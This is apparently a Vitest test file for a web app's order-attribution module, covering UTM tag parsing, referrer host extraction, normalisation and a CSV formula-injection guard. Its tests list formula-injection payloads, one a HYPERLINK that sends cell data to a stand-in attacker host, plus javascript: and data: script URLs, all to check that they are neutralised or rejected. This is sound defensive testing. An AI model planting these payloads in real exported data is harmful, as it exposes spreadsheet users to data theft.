import { describe, expect, it } from "vitest";
import {
  ATTRIBUTION_CSV_HEADER,
  EMPTY_ATTRIBUTION,
  attributionColumns,
  attributionCsvValues,
  attributionSchema,
  formatAttribution,
  nextStoredAttribution,
  normalizeAttributionValue,
  parseAttribution,
  referrerHostOf,
  utmFromSearch,
  type Attribution,
} from "@/lib/attribution";
import { csvCell } from "@/lib/csv";

/**
 * Order attribution — the pure rule in `src/lib/attribution.ts` (PLAN-ORDER-ATTRIBUTION.md).
 *
 * The property under test throughout is **"never refuses, never lies"**: every function answers
 * `null` for input it does not like rather than throwing, and nothing it keeps can be longer or
 * stranger than the column it lands in. The DB-backed half (what `createPendingOrder()` writes)
 * is `attribution-checkout.test.ts`.
 */

const SELF = "https://www.eventsforge.app";

describe("normalizeAttributionValue", () => {
  it("trims and collapses internal whitespace", () => {
    expect(normalizeAttributionValue("  spring   launch \t 2026 ")).toBe("spring launch 2026");
    expect(normalizeAttributionValue("a\n\nb")).toBe("a b");
  });

  it("keeps case — the poster says IMG-07 and the dashboard must too (D7)", () => {
    expect(normalizeAttributionValue("IMG-07")).toBe("IMG-07");
    expect(normalizeAttributionValue("Instagram")).toBe("Instagram");
  });

  it("strips control characters", () => {
    const out = normalizeAttributionValue("a\u0000b\u0007c\u001bd");
    expect(out).not.toMatch(/[\u0000-\u001f]/);
    expect(out).toContain("a");
    expect(out).toContain("d");
  });

  it("strips a zero-width space copied out of a chat app", () => {
    const out = normalizeAttributionValue("IMG\u200B-07");
    expect(out).not.toContain("\u200B");
    // A value that is *only* invisible characters is nothing at all.
    expect(normalizeAttributionValue("\u200B\u200B")).toBeNull();
    expect(normalizeAttributionValue("\u200B x \u200B")).toBe("x");
  });

  it("caps at 100 code points", () => {
    const out = normalizeAttributionValue("x".repeat(150));
    expect(out).not.toBeNull();
    expect(Array.from(out!).length).toBe(100);
  });

  it("counts code points, not UTF-16 units, and never splits a surrogate pair", () => {
    // 101 emoji = 202 UTF-16 units. A unit-based slice(0, 100) would keep 50 emoji; a code-point
    // cap keeps 100, every one whole.
    const out = normalizeAttributionValue("😀".repeat(101))!;
    expect(Array.from(out).length).toBe(100);
    expect(out).toBe("😀".repeat(100));
    // No lone surrogate survived.
    expect(out).not.toMatch(/[\uD800-\uDBFF](?![\uDC00-\uDFFF])|(?<![\uD800-\uDBFF])[\uDC00-\uDFFF]/);

    // The boundary case: the emoji sits exactly on the 100th code point.
    const edge = normalizeAttributionValue("a".repeat(99) + "😀" + "b")!;
    expect(Array.from(edge).length).toBe(100);
    expect(edge.endsWith("😀")).toBe(true);
  });

  it("honours a caller's own cap", () => {
    expect(normalizeAttributionValue("abcdef", 3)).toBe("abc");
  });

  it("returns null for non-strings, empty input and anything over 2000 characters", () => {
    for (const bad of [undefined, null, 42, true, {}, [], ["a"], Symbol("x")]) {
      expect(normalizeAttributionValue(bad)).toBeNull();
    }
    expect(normalizeAttributionValue("")).toBeNull();
    expect(normalizeAttributionValue("   \t\n ")).toBeNull();
    // Dropped, not truncated: this is not a tag somebody typed.
    expect(normalizeAttributionValue("x".repeat(2001))).toBeNull();
    expect(normalizeAttributionValue("x".repeat(2000))).not.toBeNull();
  });
});

describe("referrerHostOf", () => {
  it("returns the host only, lowercased, dropping path and query (D6)", () => {
    expect(referrerHostOf("https://L.Instagram.COM/some/path?next=https://evil.test&token=secret#frag", SELF)).toBe(
      "l.instagram.com"
    );
    expect(referrerHostOf("http://example.org/")).toBe("example.org");
  });

  it("never leaks the other site's query string into the result", () => {
    const out = referrerHostOf("https://news.example.com/a?email=someone@private.test", SELF)!;
    expect(out).not.toContain("?");
    expect(out).not.toContain("private.test");
  });

  it("is null for a same-origin referrer", () => {
    expect(referrerHostOf(`${SELF}/o/some-org`, SELF)).toBeNull();
    // Case in the host must not defeat the comparison.
    expect(referrerHostOf("https://WWW.EVENTSFORGE.APP/e/x", SELF)).toBeNull();
  });

  it("is null for empty, non-http(s) and unparseable referrers", () => {
    expect(referrerHostOf(null, SELF)).toBeNull();
    expect(referrerHostOf(undefined, SELF)).toBeNull();
    expect(referrerHostOf("", SELF)).toBeNull();
    expect(referrerHostOf("javascript:alert(1)", SELF)).toBeNull();
    expect(referrerHostOf("data:text/html,<script>alert(1)</script>", SELF)).toBeNull();
    expect(referrerHostOf("android-app://com.instagram.android", SELF)).toBeNull();
    expect(referrerHostOf("not a url at all", SELF)).toBeNull();
    expect(referrerHostOf("://", SELF)).toBeNull();
  });
});

describe("utmFromSearch", () => {
  it("reads the five utm_* parameters", () => {
    expect(
      utmFromSearch("?utm_source=instagram&utm_medium=social&utm_campaign=launch&utm_content=IMG-07&utm_term=chess")
    ).toEqual({
      utmSource: "instagram",
      utmMedium: "social",
      utmCampaign: "launch",
      utmContent: "IMG-07",
      utmTerm: "chess",
      referrerHost: null,
    });
  });

  it("decodes %20 and +", () => {
    const out = utmFromSearch("?utm_campaign=spring%20launch&utm_term=hello+world");
    expect(out?.utmCampaign).toBe("spring launch");
    expect(out?.utmTerm).toBe("hello world");
  });

  it("works without the leading question mark", () => {
    expect(utmFromSearch("utm_source=x")?.utmSource).toBe("x");
  });

  it("ignores click ids entirely (D5)", () => {
    expect(utmFromSearch("?fbclid=abc&gclid=def&igsh=ghi&ttclid=jkl")).toBeNull();

    const mixed = utmFromSearch("?utm_source=instagram&fbclid=abc&gclid=def&igsh=ghi");
    expect(mixed).not.toBeNull();
    expect(JSON.stringify(mixed)).not.toMatch(/abc|def|ghi/);
  });

  it("is null when there is no utm_* at all, or only blank ones", () => {
    expect(utmFromSearch("")).toBeNull();
    expect(utmFromSearch(null)).toBeNull();
    expect(utmFromSearch(undefined)).toBeNull();
    expect(utmFromSearch("?ref=friend&page=2")).toBeNull();
    expect(utmFromSearch("?utm_source=&utm_medium=%20%20")).toBeNull();
  });

  it("normalises each value like any other", () => {
    expect(utmFromSearch(`?utm_content=${"y".repeat(500)}`)?.utmContent).toHaveLength(100);
  });
});

describe("nextStoredAttribution — plan D4", () => {
  const tagged: Attribution = {
    utmSource: "instagram",
    utmMedium: "social",
    utmCampaign: "launch",
    utmContent: "IMG-07",
    utmTerm: null,
    referrerHost: "l.instagram.com",
  };

  it("a tagged landing replaces whatever is stored, carrying this landing's referrer host", () => {
    const out = nextStoredAttribution(tagged, {
      search: "?utm_source=newsletter&utm_content=week-3",
      referrer: "https://mail.google.com/mail/u/0/",
      selfOrigin: SELF,
    });
    expect(out).toEqual({
      utmSource: "newsletter",
      utmMedium: null,
      utmCampaign: null,
      utmContent: "week-3",
      utmTerm: null,
      referrerHost: "mail.google.com",
    });
  });

  it("a tagged landing with no external referrer still replaces, with a null host", () => {
    const out = nextStoredAttribution(tagged, {
      search: "?utm_source=whatsapp",
      referrer: "",
      selfOrigin: SELF,
    });
    expect(out?.utmSource).toBe("whatsapp");
    // Not the previous touch's host: this landing had none.
    expect(out?.referrerHost).toBeNull();
    expect(out?.utmContent).toBeNull();
  });

  it("an untagged external landing is recorded when nothing is stored", () => {
    const out = nextStoredAttribution(null, {
      search: "",
      referrer: "https://www.google.com/search?q=chess",
      selfOrigin: SELF,
    });
    expect(out).toEqual({ ...EMPTY_ATTRIBUTION, referrerHost: "www.google.com" });
  });

  it("an untagged external landing is also recorded over an all-empty stored value", () => {
    const out = nextStoredAttribution(
      { ...EMPTY_ATTRIBUTION },
      { search: "", referrer: "https://www.google.com/", selfOrigin: SELF }
    );
    expect(out?.referrerHost).toBe("www.google.com");
  });

  it("an untagged external landing never overwrites a stored touch", () => {
    // Tagged link, then a wander in from a search result: the post still gets the credit.
    expect(
      nextStoredAttribution(tagged, {
        search: "",
        referrer: "https://www.google.com/",
        selfOrigin: SELF,
      })
    ).toBeNull();
    // Nor does it overwrite an earlier referrer-only record.
    expect(
      nextStoredAttribution(
        { ...EMPTY_ATTRIBUTION, referrerHost: "news.example.com" },
        { search: "", referrer: "https://www.google.com/", selfOrigin: SELF }
      )
    ).toBeNull();
  });

  it("an untagged same-origin or direct landing changes nothing", () => {
    for (const stored of [null, tagged]) {
      expect(
        nextStoredAttribution(stored, { search: "", referrer: `${SELF}/o/acme`, selfOrigin: SELF })
      ).toBeNull();
      expect(nextStoredAttribution(stored, { search: "", referrer: "", selfOrigin: SELF })).toBeNull();
    }
  });

  it("an untagged landing carrying only click ids is untagged", () => {
    expect(
      nextStoredAttribution(null, { search: "?fbclid=abc", referrer: "", selfOrigin: SELF })
    ).toBeNull();
  });
});

describe("parseAttribution and attributionSchema — D2, they cannot fail", () => {
  const hostile: unknown[] = [
    42,
    -1,
    NaN,
    true,
    "x",
    "x".repeat(10_000),
    [],
    [{ utmSource: "a" }],
    null,
    undefined,
    {},
    () => "x",
    { utmSource: 42, utmContent: "x".repeat(5000) },
    { utmSource: { nested: "a" }, utmMedium: ["b"] },
  ];

  it("parseAttribution returns null for anything that is not an object carrying a value", () => {
    for (const bad of hostile) {
      expect(() => parseAttribution(bad)).not.toThrow();
    }
    for (const bad of [42, "x", "x".repeat(10_000), [], [{ utmSource: "a" }], null, undefined, {}]) {
      expect(parseAttribution(bad)).toBeNull();
    }
  });

  it("attributionSchema.parse never throws, and yields null for each", () => {
    for (const bad of hostile) {
      let out: unknown;
      expect(() => {
        out = attributionSchema.parse(bad);
      }).not.toThrow();
      expect(out).toBeNull();
    }
  });

  it("keeps the good fields of a half-bad object and drops the bad ones", () => {
    const out = parseAttribution({ utmSource: "instagram", utmMedium: 42, utmContent: "x".repeat(5000) });
    expect(out).toEqual({ ...EMPTY_ATTRIBUTION, utmSource: "instagram" });
  });

  it("re-normalises every field and ignores unknown keys", () => {
    const out = parseAttribution({
      utmSource: "  Instagram  ",
      utmContent: "IMG\u200B07",
      referrerHost: "L.Instagram.com",
      isAdmin: true,
      orgId: "someone-elses",
    });
    expect(out?.utmSource).toBe("Instagram");
    expect(out?.utmContent).not.toContain("\u200B");
    expect(out?.referrerHost).toBe("L.Instagram.com");
    expect(Object.keys(out!).sort()).toEqual(Object.keys(EMPTY_ATTRIBUTION).sort());
  });

  it("a well-formed object round-trips through the schema", () => {
    const good: Attribution = {
      utmSource: "instagram",
      utmMedium: "social",
      utmCampaign: "launch",
      utmContent: "IMG-07",
      utmTerm: null,
      referrerHost: "l.instagram.com",
    };
    expect(attributionSchema.parse(good)).toEqual(good);
  });

  it("attributionColumns always returns all six keys", () => {
    expect(attributionColumns(null)).toEqual(EMPTY_ATTRIBUTION);
    expect(attributionColumns(undefined)).toEqual(EMPTY_ATTRIBUTION);
    expect(attributionColumns({ ...EMPTY_ATTRIBUTION, utmSource: "x" })).toEqual({
      ...EMPTY_ATTRIBUTION,
      utmSource: "x",
    });
    // Re-normalised even when a caller hands it something raw.
    expect(
      attributionColumns({ ...EMPTY_ATTRIBUTION, utmSource: "  padded  " }).utmSource
    ).toBe("padded");
  });
});

describe("formatAttribution", () => {
  it("joins the utm values with a middle dot", () => {
    expect(
      formatAttribution({
        utmSource: "instagram",
        utmMedium: "social",
        utmCampaign: "launch",
        utmContent: "IMG-07",
        utmTerm: null,
        referrerHost: null,
      })
    ).toBe("instagram · social · launch · IMG-07");
  });

  it("skips the unknown ones", () => {
    expect(formatAttribution({ ...EMPTY_ATTRIBUTION, utmSource: "instagram", utmContent: "IMG-07" })).toBe(
      "instagram · IMG-07"
    );
  });

  it("falls back to the referrer host when there are no utm values", () => {
    expect(formatAttribution({ ...EMPTY_ATTRIBUTION, referrerHost: "l.instagram.com" })).toBe(
      "via l.instagram.com"
    );
  });

  it("prefers the utm line over the referrer when both exist", () => {
    const out = formatAttribution({ ...EMPTY_ATTRIBUTION, utmSource: "x", referrerHost: "l.instagram.com" });
    expect(out).toBe("x");
  });

  it("is null when there is nothing to show", () => {
    expect(formatAttribution(null)).toBeNull();
    expect(formatAttribution(undefined)).toBeNull();
    expect(formatAttribution({ ...EMPTY_ATTRIBUTION })).toBeNull();
  });
});

describe("attributionCsvValues and the formula guard", () => {
  it("is aligned with ATTRIBUTION_CSV_HEADER, in order", () => {
    expect(ATTRIBUTION_CSV_HEADER).toEqual([
      "UTM source",
      "UTM medium",
      "UTM campaign",
      "UTM content",
      "UTM term",
      "Referrer",
    ]);
    const values = attributionCsvValues({
      utmSource: "s",
      utmMedium: "m",
      utmCampaign: "c",
      utmContent: "ct",
      utmTerm: "t",
      referrerHost: "r.example",
    });
    expect(values).toEqual(["s", "m", "c", "ct", "t", "r.example"]);
    expect(values).toHaveLength(ATTRIBUTION_CSV_HEADER.length);
  });

  it("yields empty strings for unknown values and for no attribution at all", () => {
    expect(attributionCsvValues(null)).toEqual(["", "", "", "", "", ""]);
    expect(attributionCsvValues({ ...EMPTY_ATTRIBUTION, utmContent: "IMG-07" })).toEqual([
      "",
      "",
      "",
      "IMG-07",
      "",
      "",
    ]);
  });

  it("csvCell neutralises a leading formula character in an attacker-typed tag", () => {
    // The tag is typed by whoever crafted the link, and lands in a spreadsheet an organizer opens.
    // Run it through the real intake first: normalisation does not remove these characters.
    const attacks = [
      '=HYPERLINK("https://evil.test/?x="&A1,"click me")',
      "+SUM(1,1)",
      "-2+3",
      "@SUM(A1:A9)",
      "=1+1",
    ];
    for (const attack of attacks) {
      const parsed = parseAttribution({ utmContent: attack, utmSource: attack, utmTerm: attack });
      expect(parsed).not.toBeNull();
      for (const raw of attributionCsvValues(parsed)) {
        if (!raw) continue;
        const cell = csvCell(raw);
        // After an optional opening quote, the first character must not be a formula trigger.
        const first = cell.replace(/^"/, "").charAt(0);
        expect(["=", "+", "-", "@"]).not.toContain(first);
        expect(cell.replace(/^"/, "")).toMatch(/^'/);
      }
    }
  });

  it("csvCell keeps the guard inside the quotes for a value that also needs quoting", () => {
    const cell = csvCell('=HYPERLINK("a","b")');
    expect(cell.startsWith(`"'=`)).toBe(true);
    expect(cell.endsWith('"')).toBe(true);
  });

  it("csvCell leaves an ordinary tag alone", () => {
    expect(csvCell("IMG-07")).toBe("IMG-07");
    expect(csvCell("l.instagram.com")).toBe("l.instagram.com");
  });
});

describe("lone surrogates and the ILIKE escape (review fixes)", () => {
  it("normalizeAttributionValue strips a lone surrogate but keeps a real pair", async () => {
    const { normalizeAttributionValue } = await import("@/lib/attribution");
    expect(normalizeAttributionValue("a\ud800b")).toBe("a b");
    expect(normalizeAttributionValue("\udfff")).toBeNull();
    expect(normalizeAttributionValue("fest \u{1F389}")).toBe("fest \u{1F389}");
    const out = normalizeAttributionValue("x\ud83dy") ?? "";
    expect(/\p{Cs}/u.test(out)).toBe(false);
  });

  it("escapeIlike makes %, _ and backslash literal", async () => {
    const { escapeIlike } = await import("@/lib/attribution");
    expect(escapeIlike("IMG_07")).toBe("IMG\\_07");
    expect(escapeIlike("50%")).toBe("50\\%");
    expect(escapeIlike("a\\b")).toBe("a\\\\b");
    expect(escapeIlike("plain")).toBe("plain");
  });
});
